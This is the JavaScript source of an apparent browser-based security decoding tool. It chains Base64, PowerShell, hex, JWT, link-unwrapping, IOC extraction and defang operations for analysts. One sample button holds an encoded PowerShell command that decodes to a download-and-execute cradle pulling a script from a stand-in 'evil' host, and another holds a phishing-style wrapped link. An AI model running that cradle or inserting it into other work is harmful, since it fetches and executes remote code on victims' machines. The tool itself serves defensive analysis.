(() => {
  const $ = (id) => document.getElementById(id);
  if (!$("tool-secchef")) return;

  const esc = (s) =>
    String(s || "").replace(/[&<>"']/g, (c) => ({ "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;", "'": "&#39;" }[c]));

  const digestHex = async (algo, text) => {
    const buf = new TextEncoder().encode(text);
    const hash = await crypto.subtle.digest(algo, buf);
    return Array.from(new Uint8Array(hash)).map((b) => b.toString(16).padStart(2, "0")).join("");
  };

  const b64ToBytes = (str) => {
    let clean = str.trim().replace(/[\r\n\s]/g, "").replace(/-/g, "+").replace(/_/g, "/");
    while (clean.length % 4 !== 0) clean += "=";
    const bin = atob(clean);
    const bytes = new Uint8Array(bin.length);
    for (let i = 0; i < bin.length; i++) bytes[i] = bin.charCodeAt(i);
    return bytes;
  };

  const OPS = {
    fromBase64: {
      label: "From Base64",
      fn: (s) => new TextDecoder("utf-8", { fatal: false }).decode(b64ToBytes(s))
    },
    toBase64: {
      label: "To Base64",
      fn: (s) => {
        const bytes = new TextEncoder().encode(s);
        let bin = "";
        bytes.forEach((b) => { bin += String.fromCharCode(b); });
        return btoa(bin);
      }
    },
    psDecode: {
      label: "PowerShell -enc (UTF-16LE)",
      fn: (s) => {
        const m = s.match(/(?:-e(?:nc(?:odedcommand)?)?\s+["']?)([A-Za-z0-9+/=_-]{8,})/i);
        const payload = m ? m[1] : s.trim();
        const bytes = b64ToBytes(payload);
        // Detect UTF-16LE (every second byte is 0x00 for ASCII) vs UTF-8
        let zeros = 0;
        for (let i = 1; i < Math.min(bytes.length, 40); i += 2) if (bytes[i] === 0) zeros++;
        const enc = zeros >= Math.floor(Math.min(bytes.length, 40) / 4) ? "utf-16le" : "utf-8";
        return new TextDecoder(enc, { fatal: false }).decode(bytes);
      }
    },
    urlDecode: {
      label: "URL Decode",
      fn: (s) => {
        try { return decodeURIComponent(s.replace(/\+/g, " ")); } catch (_) { return unescape(s); }
      }
    },
    urlEncode: {
      label: "URL Encode",
      fn: (s) => encodeURIComponent(s)
    },
    fromHex: {
      label: "From Hex",
      fn: (s) => {
        const clean = s.replace(/0x|\\x|[^0-9a-fA-F]/g, "");
        const bytes = new Uint8Array(Math.floor(clean.length / 2));
        for (let i = 0; i < bytes.length; i++) bytes[i] = parseInt(clean.slice(i * 2, i * 2 + 2), 16);
        return new TextDecoder("utf-8", { fatal: false }).decode(bytes);
      }
    },
    toHex: {
      label: "To Hex",
      fn: (s) => Array.from(new TextEncoder().encode(s)).map((b) => b.toString(16).padStart(2, "0")).join(" ")
    },
    htmlDecode: {
      label: "HTML Entities Decode",
      fn: (s) => {
        const doc = new DOMParser().parseFromString(s, "text/html");
        return doc.documentElement.textContent || "";
      }
    },
    unicodeDecode: {
      label: "Unicode \\uXXXX Decode",
      fn: (s) => s.replace(/\\u([0-9a-fA-F]{4})/g, (_, h) => String.fromCharCode(parseInt(h, 16)))
    },
    unwrapLinks: {
      label: "Unwrap SafeLinks / Proofpoint",
      fn: (s) => s.split(/\r?\n/).map((line) => {
        const trimmed = line.trim();
        if (!trimmed) return "";
        // Microsoft SafeLinks
        if (/safelinks\.protection\.outlook\.com/i.test(trimmed)) {
          try {
            const u = new URL(trimmed).searchParams.get("url");
            if (u) return decodeURIComponent(u);
          } catch (_) {}
        }
        // Proofpoint v3: https://urldefense.com/v3/__https://target/__;...
        const pp3 = trimmed.match(/urldefense(?:\.proofpoint)?\.com\/v3\/__(.+?)__;/i);
        if (pp3) return pp3[1];
        // Proofpoint v2: u=https-3A__...
        if (/urldefense\.proofpoint\.com\/v2\/url/i.test(trimmed)) {
          try {
            const rawU = new URL(trimmed).searchParams.get("u") || "";
            if (rawU) return decodeURIComponent(rawU.replace(/_/g, "/").replace(/-([0-9A-F]{2})/gi, "%$1"));
          } catch (_) {}
        }
        // Mimecast / generic ?url=
        if (/mimecast\.com|protect-.*\.mimecast/i.test(trimmed)) {
          try {
            const u = new URL(trimmed).searchParams.get("url") || new URL(trimmed).searchParams.get("domain");
            if (u) return decodeURIComponent(u);
          } catch (_) {}
        }
        return line;
      }).join("\n")
    },
    jwtDecode: {
      label: "Decode JWT",
      fn: (s) => {
        const tok = s.trim().replace(/^Bearer\s+/i, "");
        const parts = tok.split(".");
        if (parts.length < 2) throw new Error("Not a valid JWT (expected header.payload.signature)");
        const header = JSON.parse(new TextDecoder().decode(b64ToBytes(parts[0])));
        const payload = JSON.parse(new TextDecoder().decode(b64ToBytes(parts[1])));
        const notes = [];
        if (payload.exp) {
          const expDate = new Date(payload.exp * 1000);
          notes.push(`exp: ${expDate.toISOString()} (${expDate.getTime() < Date.now() ? "EXPIRED" : "ACTIVE"})`);
        }
        if (payload.iat) notes.push(`iat: ${new Date(payload.iat * 1000).toISOString()}`);
        if (payload.upn || payload.unique_name) notes.push(`user: ${payload.upn || payload.unique_name}`);
        if (payload.appid || payload.azp) notes.push(`app: ${payload.appid || payload.azp}`);
        if (payload.scp) notes.push(`scopes: ${payload.scp}`);
        return `${notes.length ? `// ${notes.join(" | ")}\n` : ""}// HEADER\n${JSON.stringify(header, null, 2)}\n\n// PAYLOAD\n${JSON.stringify(payload, null, 2)}`;
      }
    },
    extractIocs: {
      label: "Extract IOCs",
      fn: (s) => {
        const clean = s.replace(/hxxps?/gi, (m) => m.toLowerCase().startsWith("hxxps") ? "https" : "http").replace(/\[\.\]/g, ".").replace(/\(\.\)/g, ".");
        const u = (arr) => Array.from(new Set(arr || []));
        const ips = u(clean.match(/\b(?:(?:25[0-5]|2[0-4]\d|1?\d?\d)\.){3}(?:25[0-5]|2[0-4]\d|1?\d?\d)\b/g));
        const urls = u(clean.match(/https?:\/\/[^\s"'<>)\]]+/gi));
        const emails = u(clean.match(/[A-Z0-9._%+-]+@[A-Z0-9.-]+\.[A-Z]{2,63}/gi));
        const hashes = u(clean.match(/\b(?:[a-fA-F0-9]{64}|[a-fA-F0-9]{40}|[a-fA-F0-9]{32})\b/g));
        const cves = u(clean.toUpperCase().match(/CVE-\d{4}-\d{4,7}/g));
        const out = [];
        if (cves.length) out.push(`# CVEs (${cves.length})\n${cves.join("\n")}`);
        if (ips.length) out.push(`# IPv4 (${ips.length})\n${ips.join("\n")}`);
        if (urls.length) out.push(`# URLs (${urls.length})\n${urls.join("\n")}`);
        if (emails.length) out.push(`# Emails (${emails.length})\n${emails.join("\n")}`);
        if (hashes.length) out.push(`# Hashes (${hashes.length})\n${hashes.join("\n")}`);
        return out.length ? out.join("\n\n") : "No IOCs detected.";
      }
    },
    defang: {
      label: "Defang IOCs",
      fn: (s) => s
        .replace(/https:\/\//gi, "hxxps://")
        .replace(/http:\/\//gi, "hxxp://")
        .replace(/(\b(?:\d{1,3}\.){3}\d{1,3}\b|\b[a-z0-9-]+(?:\.[a-z0-9-]+)+\b)/gi, (m) => m.replace(/\./g, "[.]"))
    },
    refang: {
      label: "Refang IOCs",
      fn: (s) => s
        .replace(/hxxps:\/\//gi, "https://")
        .replace(/hxxp:\/\//gi, "http://")
        .replace(/\[\.\]/g, ".")
        .replace(/\(\.\)/g, ".")
        .replace(/\[:\]/g, ":")
    },
    timestamps: {
      label: "Convert Timestamps",
      fn: (s) => s.split(/\r?\n/).map((line) => {
        const t = line.trim();
        if (!t) return "";
        let d = null;
        if (/^\d{18}$/.test(t)) {
          // Windows FILETIME / AD 100ns ticks since 1601-01-01
          d = new Date(Number(BigInt(t) / 10000n - 11644473600000n));
        } else if (/^\d{13}$/.test(t)) {
          d = new Date(Number(t));
        } else if (/^\d{10}$/.test(t)) {
          d = new Date(Number(t) * 1000);
        } else {
          const parsed = Date.parse(t);
          if (!Number.isNaN(parsed)) d = new Date(parsed);
        }
        if (!d || Number.isNaN(d.getTime())) return `${t} -> (unrecognized timestamp)`;
        const nz = d.toLocaleString("en-NZ", { timeZone: "Pacific/Auckland", hour12: false });
        return `${t}\n  UTC:  ${d.toISOString()}\n  NZ:   ${nz} (Pacific/Auckland)\n  Unix: ${Math.floor(d.getTime() / 1000)}`;
      }).join("\n")
    },
    sha256: { label: "SHA-256", fn: (s) => digestHex("SHA-256", s) },
    sha1: { label: "SHA-1", fn: (s) => digestHex("SHA-1", s) },
    jsonPretty: { label: "JSON Pretty", fn: (s) => JSON.stringify(JSON.parse(s), null, 2) },
    sortUnique: {
      label: "Sort & Unique Lines",
      fn: (s) => Array.from(new Set(s.split(/\r?\n/).map((l) => l.trim()).filter(Boolean))).sort().join("\n")
    }
  };

  let recipe = [];

  const renderRecipe = () => {
    const { el, replace } = window.SecDOM;
    const bar = $("sc-recipe");
    $("sc-step-count").textContent = `${recipe.length} step${recipe.length === 1 ? "" : "s"}`;
    if (recipe.length === 0) {
      replace(bar, el("span", { class: "metric-dim mono" }, "Click an operation on the left to build a recipe chain (auto-bakes live)."));
      return;
    }
    const nodes = [];
    recipe.forEach((opKey, idx) => {
      if (idx > 0) nodes.push(el("span", { class: "recipe-arrow" }, "→"));
      nodes.push(el("span", { class: "recipe-chip" },
        el("span", { class: "recipe-num" }, `${idx + 1}.`),
        el("span", null, OPS[opKey].label),
        el("button", {
          type: "button",
          class: "recipe-rm",
          "aria-label": "Remove step",
          onClick: () => {
            recipe.splice(idx, 1);
            renderRecipe();
            bake();
          }
        }, "×")
      ));
    });
    replace(bar, ...nodes);
  };

  const bake = async () => {
    const input = $("sc-input").value;
    $("sc-in-stats").textContent = `${input.length} chars · ${input ? input.split(/\r?\n/).length : 0} lines`;
    if (recipe.length === 0) {
      $("sc-output").value = input;
      $("sc-status").textContent = "";
      return;
    }
    let val = input;
    try {
      for (let i = 0; i < recipe.length; i++) {
        const op = OPS[recipe[i]];
        val = await op.fn(val);
      }
      $("sc-output").value = val;
      $("sc-status").textContent = `✓ Baked (${val.length} chars)`;
    } catch (err) {
      $("sc-status").textContent = `⚠ Error: ${err && err.message ? err.message : "Invalid input for operation"}`;
    }
  };

  document.querySelectorAll("[data-op]").forEach((btn) => {
    btn.addEventListener("click", () => {
      recipe.push(btn.dataset.op);
      renderRecipe();
      bake();
    });
  });

  $("sc-input").addEventListener("input", bake);
  $("sc-clear-recipe").addEventListener("click", () => {
    recipe = [];
    renderRecipe();
    bake();
  });
  $("sc-swap").addEventListener("click", () => {
    $("sc-input").value = $("sc-output").value;
    recipe = [];
    renderRecipe();
    bake();
  });
  $("sc-copy").addEventListener("click", async () => {
    try {
      await navigator.clipboard.writeText($("sc-output").value);
      const b = $("sc-copy");
      const orig = b.textContent;
      b.textContent = "✓ Copied!";
      setTimeout(() => { b.textContent = orig; }, 1400);
    } catch (_) {}
  });

  $("sc-sample-ps").addEventListener("click", () => {
    $("sc-input").value = "powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AZQB2AGkAbAAuAGUAeABhAG0AcABsAGUALwBwAC4AcABzADEAJwApAA==";
    recipe = ["psDecode", "defang"];
    renderRecipe();
    bake();
  });
  $("sc-sample-sl").addEventListener("click", () => {
    $("sc-input").value = "https://nam12.safelinks.protection.outlook.com/?url=https%3A%2F%2Fevil-login.example%2Fauth%3Femail%3Duser%2540company.co.nz&data=05";
    recipe = ["unwrapLinks", "defang"];
    renderRecipe();
    bake();
  });
})();
